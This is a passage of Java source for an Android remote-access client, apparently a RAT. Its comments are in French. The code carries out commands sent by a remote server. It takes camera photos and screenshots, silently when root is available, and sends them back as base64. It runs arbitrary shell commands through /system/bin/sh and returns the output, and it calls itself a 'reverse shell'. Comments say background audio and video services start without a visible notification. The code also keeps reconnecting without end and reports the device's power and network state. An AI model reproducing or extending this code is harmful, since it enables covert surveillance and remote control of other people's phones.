                    // [FIX] l'image est renvoyee via une frame payload (pas d'ecriture brute
                    // qui desynchroniserait le framing du serveur)
                    sendResponse("takepic", "IMAGE\n");
                    cameraPreview.startUpWithCallback(id, new CameraPreview.PhotoCallback() {
                        @Override
                        public void onPhoto(String base64) {
                            if (base64 == null || base64.isEmpty()) {
                                sendResponse("takepic", "Echec de la photo (camera indisponible ou occupee).\n");
                            } else {
                                sendResponse("takepic-image", base64);
                            }
                        }
                    });
                } catch (NumberFormatException e) {
                    sendResponse("takepic", "Usage: takepic <cameraId> (voir camList)\n");
                }
                break;

            case "screenshot":
            case "screencap":
                // Capture d'ecran : root silencieux (screencap), sinon repli
                // MediaProjection avec consentement systeme sur l'appareil.
                sendResponse("screenshot", "Capture d'ecran en cours...\n");
                ScreenCapture.capture(context, new ScreenCapture.Callback() {
                    @Override
                    public void onResult(String base64, String error) {
                        if (base64 != null && !base64.isEmpty()) {
                            sendResponse("screenshot-image", base64);
                        } else {
                            sendResponse("screenshot", "Echec capture d'ecran: " +
                                    (error == null ? "inconnu" : error) + "\n");
                        }
                    }
                });
                break;

            case "clear":
                sendResponse("clear", "Hello there, welcome to reverse shell \n");
                break;

            case "exit":
            case "bye":
                sendResponse("bye", "Goodbye\n");
                try {
                    Thread.sleep(150);
                } catch (InterruptedException ignored) {
                }
                // [FIX] seule la desinstallation doit couper definitivement la
                // connexion : on ferme uniquement la session courante, la boucle
                // de reconnexion infinie se reconnecte automatiquement.
                markClose("exit_cmd");
                wakeReconnect = true;
                closeQuietly();
                break;

            default:
                // Commande inconnue : on tente quand même en mode shell one-shot si le serveur l'envoie
                if (!action.isEmpty()) {
                    // [FIX] le payload d'une frame 'cmd' contient DEJA la commande complete
                    // (ex: "echo hello") : ne pas la prefixer avec le premier mot.
                    String shellCmd = (fromCmdFrame && !payload.isEmpty())
                            ? payload
                            : action + (payload.isEmpty() ? "" : " " + payload);
                    executeShellCommand(shellCmd);
                } else {
                    sendResponse("error", "Unknown Command\n");
                }
                break;
        }
        } catch (Throwable t) {
            // [FIX] une commande qui echoue ne doit JAMAIS couper la session :
            // on renvoie une erreur et le thread lecteur continue (ping/pong, commandes suivantes).
            Log.e(TAG, "Erreur commande '" + action + "'", t);
            sendResponse("error", "Erreur commande '" + action + "': " + t + "\n");
        }
    }

    /** [v9] Fallback permission : refuse uniquement la fonctionnalite concernee. */
    private boolean requirePermission(String action, String permission, String label) {
        if (PermissionManager.isGranted(context, permission)) {
            return true;
        }
        sendResponse(action, "Permission " + label
                + " non accordee : fonctionnalite desactivee.\n");
        return false;
    }

    /** Demarre un service de fond interne (audio/video) sans notification visible. */
    private void startBackgroundService(Intent intent, final String actionName) {
        try {
            context.startService(intent);
        } catch (Throwable t) {
            Log.e(TAG, "startService " + actionName + " impossible", t);
            sendResponse("error", "Erreur commande '" + actionName + "': " + t + "\n");
        }
    }

    /** Execute une tache hors du thread lecteur, avec capture d'erreur. */
    private void runAsyncCommand(final String action, final Runnable task) {
        trace(context, "run:" + action);
        COMMAND_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                try {
                    task.run();
                    trace(context, "done:" + action);
                } catch (Throwable t) {
                    trace(context, "fail:" + action);
                    Log.e(TAG, "Erreur commande async '" + action + "'", t);
                    sendResponse("error", "Erreur commande '" + action + "': " + t + "\n");
                }
            }
        });
    }

    /* ------------------------------------------------------------------ */
    /* Shell one-shot                                                     */
    /* ------------------------------------------------------------------ */
    private void executeShellCommand(final String command) {
        // [FIX] execution asynchrone : une commande lente ou bloquante (ex: shell
        // interactif sans -c) ne doit JAMAIS geler le thread lecteur de frames
        // (sinon plus de pong -> session zombie, et plus aucune commande traitee).
        SHELL_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                String result = runShellCommand(command, SHELL_TIMEOUT_MS);
                sendResponse("shell-result", result);
            }
        });
    }

    private String runShellCommand(String command, long timeoutMs) {
        Process p = null;
        final StringBuffer result = new StringBuffer();
        try {
            // [FIX] '-c' : le shell execute la commande puis se termine.
            // Sans '-c', /system/bin/sh restait interactif et readLine() bloquait
            // indefiniment (stdin jamais ferme) -> thread lecteur fige.
            ProcessBuilder pb = new ProcessBuilder("/system/bin/sh", "-c", command);
            pb.redirectErrorStream(true);
            p = pb.start();
            try {
                p.getOutputStream().close();
            } catch (Exception ignored) {
            }
            final java.io.InputStream pi = p.getInputStream();
            Thread reader = new Thread(new Runnable() {
                @Override
                public void run() {
                    try (BufferedReader br = new BufferedReader(
                            new InputStreamReader(pi, StandardCharsets.UTF_8))) {
                        String line;
                        while ((line = br.readLine()) != null) {
                            result.append(line).append("\n");
                        }
                    } catch (Exception ignored) {
                    }
                }
            }, "shell-reader");
            reader.setDaemon(true);
            reader.start();

            long deadline = System.currentTimeMillis() + timeoutMs;
            boolean exited = false;
            while (System.currentTimeMillis() < deadline) {
                try {
                    p.exitValue();
                    exited = true;
                    break;
                } catch (IllegalThreadStateException stillRunning) {
                    try {
                        Thread.sleep(50);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
            if (!exited) {
                result.append("\n[commande interrompue apres ")
                        .append(timeoutMs / 1000).append("s]\n");
            }
            p.destroy();
            reader.join(500);
            return result.toString();
        } catch (Exception e) {
            Log.e(TAG, "Shell command error", e);
            return "Error: " + e.getMessage() + "\n";
        } finally {
            if (p != null) {
                try {
                    p.destroy();
                } catch (Exception ignored) {
                }
            }
        }
    }

    /* ------------------------------------------------------------------ */
    /* Envoi de reponses encadrees                                        */
    /* ------------------------------------------------------------------ */
    private void queuePendingResponse(String action, String text) {
        if (action == null || action.equalsIgnoreCase("pong")) {
            return;
        }
        synchronized (pendingResponses) {
            if (pendingResponses.size() >= MAX_PENDING_RESPONSES) {
                pendingResponses.removeFirst();
            }
            pendingResponses.addLast(new String[]{action, text == null ? "" : text});
        }
        trace(context, "queue:" + action);
    }

    private void flushPendingResponses() {
        java.util.List<String[]> copy;
        synchronized (pendingResponses) {
            if (pendingResponses.isEmpty()) {
                return;
            }
            copy = new java.util.ArrayList<>(pendingResponses);
            pendingResponses.clear();
        }
        for (String[] item : copy) {
            trace(context, "flush:" + item[0]);
            sendResponse(item[0], item[1]);
        }
    }

    private void sendResponse(final String action, final String text) {
        // [FIX] capture flux + sessionId au moment de l'appel puis ecriture differee sur
        // SEND_EXECUTOR (jamais sur le main thread, jamais entrelacee entre reponses).
        final OutputStream stream = out;
        final String sid = sessionId;
        if (stream == null) {
            queuePendingResponse(action, text);
            return;
        }
        SEND_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                try {
                    if (!JsonFrame.sendText(stream, deviceId, sid, action, "command", text)) {
                        Log.e(TAG, "sendResponse error: ecriture frame impossible");
                        // [FIX v20] la reponse est TOUJOURS conservee en attente
                        // (meme si la socket a deja ete remplacee par une nouvelle
                        // session) puis renvoyee apres le prochain hello-ack.
                        queuePendingResponse(action, text);
                        // [FIX] une ecriture qui echoue signifie une socket morte :
                        // on la ferme pour relancer immediatement la reconnexion
                        // (au lieu d'attendre le timeout de lecture de 75 s).
                        if (stream == out) {
                            markClose("ecriture_impossible");
                            wakeReconnect = true;
                            closeQuietly();
                        }
                    }
                } catch (Exception e) {
                    Log.e(TAG, "sendResponse error", e);
                    queuePendingResponse(action, text);
                    if (stream == out) {
                        markClose("ecriture_erreur:" + e.getClass().getSimpleName());
                        wakeReconnect = true;
                        closeQuietly();
                    }
                }
            }
        });
    }

    /** Envoi binaire brut (ex: image) sur le flux courant. */
    public static void writeRaw(byte[] data) {
        if (sOut == null) {
            return;
        }
        try {
            sOut.write(data);
            sOut.flush();
        } catch (Exception e) {
            Log.e(TAG, "writeRaw error", e);
        }
    }

    /* ------------------------------------------------------------------ */
    /* [DIAG] raison de fermeture, persistee pour le prochain hello        */
    /* ------------------------------------------------------------------ */
    /** Memorise la premiere raison de fermeture de la connexion courante. */
    private void markClose(String reason) {
        if (closeReason == null || closeReason.isEmpty()) {
            closeReason = (reason == null || reason.isEmpty()) ? "inconnu" : reason;
            Log.d(TAG, "Fermeture session: " + closeReason);
            trace(context, "close:" + shortTag(closeReason));
        }
    }

    /** [DIAG v6] trace circulaire persistante (12 derniers evenements) :
     *  ajoute "horodatage|tag" dans SharedPreferences. */
    public static synchronized void trace(Context ctx, String tag) {
        if (ctx == null || tag == null || tag.isEmpty()) {
            return;
        }
        try {
            SharedPreferences p = ctx.getApplicationContext()
                    .getSharedPreferences(DIAG_PREFS, Context.MODE_PRIVATE);
            String clean = shortTag(tag);
            String old = p.getString("trace", "");
            java.util.List<String> lines = new java.util.ArrayList<>();
            if (old != null && !old.isEmpty()) {
                for (String line : old.split("\n")) {
                    if (!line.isEmpty()) {
                        lines.add(line);
                    }
                }
            }
            String entry = System.currentTimeMillis() + "|" + clean;
            // [FIX v7] deduplique les evenements identiques consecutifs (ex: les
            // rafales fg_ok qui saturent le trace de 12 lignes) en gardant
            // seulement leur derniere occurrence.
            boolean replaced = false;
            if (!lines.isEmpty()) {
                String last = lines.get(lines.size() - 1);
                int sep = last.indexOf('|');
                if (sep >= 0 && clean.equals(last.substring(sep + 1))) {
                    lines.set(lines.size() - 1, entry);
                    replaced = true;
                }
            }
            if (!replaced) {
                lines.add(entry);
            }
            int start = Math.max(0, lines.size() - 12);
            StringBuilder kept = new StringBuilder();
            for (int i = start; i < lines.size(); i++) {
                if (kept.length() > 0) {
                    kept.append('\n');
                }
                kept.append(lines.get(i));
            }
            p.edit().putString("trace", kept.toString()).apply();
        } catch (Throwable ignored) {
        }
    }

    /** Tronque un tag de trace (sans espaces ni caracteres speciaux). */
    private static String shortTag(String s) {
        if (s == null) {
            return "";
        }
        StringBuilder sb = new StringBuilder(Math.min(s.length(), 44));
        for (int i = 0; i < s.length() && sb.length() < 44; i++) {
            char c = s.charAt(i);
            if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')
                    || (c >= '0' && c <= '9') || c == '_' || c == '-' || c == '.') {
                sb.append(c);
            } else if (c == ':' || c == ' ') {
                sb.append('_');
            }
        }
        return sb.toString();
    }

    /** [DIAG v6] importance actuelle du processus (125=service premier plan). */
    private static String processImportance(Context ctx) {
        try {
            ActivityManager am = (ActivityManager) ctx.getSystemService(Context.ACTIVITY_SERVICE);
            if (am == null) {
                return "?";
            }
            ActivityManager.RunningAppProcessInfo info = new ActivityManager.RunningAppProcessInfo();
            ActivityManager.getMyMemoryState(info);
            return String.valueOf(info.importance);
        } catch (Throwable t) {
            return "?";
        }
    }

    /** [DIAG v6] trace compactee : tag@-Xs,tag@-Xs,... (du plus ancien au plus recent). */
    private static String compactTrace(SharedPreferences p) {
        try {
            String raw = p.getString("trace", "");
            if (raw == null || raw.isEmpty()) {
                return "vide";
            }
            long now = System.currentTimeMillis();
            String[] lines = raw.split("\n");
            StringBuilder sb = new StringBuilder();
            for (String line : lines) {
                int sep = line.indexOf('|');
                if (sep <= 0) {
                    continue;
                }
                long ts;
                try {
                    ts = Long.parseLong(line.substring(0, sep));
                } catch (NumberFormatException nfe) {
                    continue;
                }
                long age = Math.max(0L, (now - ts) / 1000L);
                if (sb.length() > 0) {
                    sb.append(',');
                }
                sb.append(line.substring(sep + 1)).append("@-").append(age).append('s');
            }
            return sb.length() == 0 ? "vide" : sb.toString();
        } catch (Throwable t) {
            return "err";
        }
    }

    /** Persiste la raison de la coupure d'une session authentifiee. */
    private void recordDisconnect(String reason) {
        try {
            context.getSharedPreferences(DIAG_PREFS, Context.MODE_PRIVATE).edit()
                    .putString("last_close", sanitizeDiag(reason))
                    .putLong("last_close_at", System.currentTimeMillis())
                    .apply();
        } catch (Throwable ignored) {
        }
    }

    /** Resume envoye dans le hello : derniere coupure, verrous, cycles du service,
     *  importance du processus et trace des derniers evenements. */
    private String buildDiag() {
        try {
            SharedPreferences p = context.getSharedPreferences(DIAG_PREFS, Context.MODE_PRIVATE);
            String lc = p.getString("last_close", "aucun");
            long at = p.getLong("last_close_at", 0L);
            long age = at > 0L ? Math.max(0L, (System.currentTimeMillis() - at) / 1000L) : -1L;
            int creates = p.getInt("svc_creates", 0);
            int destroys = p.getInt("svc_destroys", 0);
            String power = powerDiag(context);
            long pongAge = lastPongAtMs > 0L
                    ? Math.max(0L, (System.currentTimeMillis() - lastPongAtMs) / 1000L) : -1L;
            long rxAge = lastRxAtMs > 0L
                    ? Math.max(0L, (System.currentTimeMillis() - lastRxAtMs) / 1000L) : -1L;
            return "lastClose=" + lc + " age=" + age + "s locks=" + serviceLocks
                    + " svc=" + creates + "/" + destroys
                    + " pid=" + android.os.Process.myPid()
                    + " imp=" + processImportance(context)
                    + power
                    + " pongAge=" + pongAge + "s rxAge=" + rxAge + "s"
                    + " trace=" + compactTrace(p);
        } catch (Throwable t) {
            return "diag_indisponible";
        }
    }

    /** [DIAG v8] etat batterie/Doze : batt=1 si exemption d'optimisation batterie
     *  accordee (sans elle, Android 12 Go suspend le reseau en Doze ecran eteint),
     *  sav=1 si economiseur actif, idle=1 si Doze, scr=1 si ecran allume. */
    private static String powerDiag(Context ctx) {
        try {
            PowerManager pm = (PowerManager) ctx.getSystemService(Context.POWER_SERVICE);
            if (pm == null) {
                return " batt=? sav=? idle=? scr=?";
            }
            boolean batt = Build.VERSION.SDK_INT < Build.VERSION_CODES.M
                    || pm.isIgnoringBatteryOptimizations(ctx.getPackageName());
            boolean idle = Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                    && pm.isDeviceIdleMode();
            int ds = -1;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                try {
                    ConnectivityManager cm = (ConnectivityManager)
                            ctx.getSystemService(Context.CONNECTIVITY_SERVICE);
                    if (cm != null) {
                        ds = cm.getRestrictBackgroundStatus();
                    }
                } catch (Throwable ignored) {
                }
            }
            return " batt=" + (batt ? "1" : "0")
                    + " sav=" + (pm.isPowerSaveMode() ? "1" : "0")
                    + " idle=" + (idle ? "1" : "0")
                    + " scr=" + (pm.isInteractive() ? "1" : "0")
                    + " ds=" + ds
                    + " net=" + networkDiag(ctx);
        } catch (Throwable t) {
            return " batt=? sav=? idle=? scr=? ds=? net=?";
        }
    }

    /** [DIAG v18] transport du reseau actif : wifi / mobile / eth / vpn / none. */
    private static String networkDiag(Context ctx) {
        try {
            ConnectivityManager cm = (ConnectivityManager)
                    ctx.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) {
                return "?";
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                Network active = cm.getActiveNetwork();
                if (active == null) {
                    return "none";
                }
                NetworkCapabilities caps = cm.getNetworkCapabilities(active);
                if (caps == null) {
                    return "?";
                }
                if (caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) {
                    return "wifi";
                }
                if (caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)) {
                    return "mobile";
                }
                if (caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET)) {
                    return "eth";
                }
                if (caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN)) {
                    return "vpn";
                }
                return "other";
            }
            android.net.NetworkInfo ni = cm.getActiveNetworkInfo();
            if (ni == null || !ni.isConnected()) {
                return "none";
            }
            if (ni.getType() == ConnectivityManager.TYPE_WIFI) {
                return "wifi";
            }
            if (ni.getType() == ConnectivityManager.TYPE_MOBILE) {
                return "mobile";
            }
            return "other";
        } catch (Throwable t) {
            return "?";
        }
    }

    /** Nettoie une chaine pour insertion JSON et limite sa taille. */
    private static String sanitizeDiag(String s) {
        if (s == null) {
            return "";
        }
        StringBuilder sb = new StringBuilder(Math.min(s.length(), 1200));
        for (int i = 0; i < s.length() && sb.length() < 1200; i++) {
            char c = s.charAt(i);
            if (c == '"' || c == '\\' || c == '\n' || c == '\r' || c == '\t') {
                sb.append(' ');
            } else if (c >= 0x20 && c < 0x7f) {
                sb.append(c);
            } else {
                sb.append('?');
            }
        }
        return sb.toString().replace(" ", "_");
    }

    private synchronized void closeQuietly() {
        OutputStream o = out;
        Socket s = socket;
        out = null;
        socket = null;
        connectNetwork = null;
        try {
            if (o != null) o.close();
        } catch (Exception ignored) {
        }
        try {
            if (s != null) s.close();
        } catch (Exception ignored) {
        }
    }

    // --- Acces statique pour compatibilite avec les anciens Payloads (legacy out) ---
    private static OutputStream sOut = null;

    public static OutputStream getStaticOut() {
        return sOut;
    }

    public void setStaticOut(OutputStream os) {
        sOut = os;
    }

    public boolean isConnected() {
        return socket != null && !socket.isClosed() && out != null;
    }

    public boolean isRunning() {
        return running;
    }

    public String getDeviceId() {
        return deviceId;
    }

    /* Petit helper JSON sans dependance org.json (evite les conflits de build) */
    private static class JSONObjectLike {
        private final java.util.Map<String, String> map = new java.util.LinkedHashMap<>();
        public JSONObjectLike put(String k, String v) { map.put(k, v); return this; }
        @Override
        public String toString() {
            StringBuilder sb = new StringBuilder("{");
            boolean first = true;
            for (java.util.Map.Entry<String, String> e : map.entrySet()) {
                if (!first) sb.append(",");
                sb.append("\"").append(escapeJson(e.getKey())).append("\":\"").append(escapeJson(e.getValue())).append("\"");
                first = false;
            }
            sb.append("}");
            return sb.toString();
        }
        private String escapeJson(String s) {
            return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t");
        }
    }
}
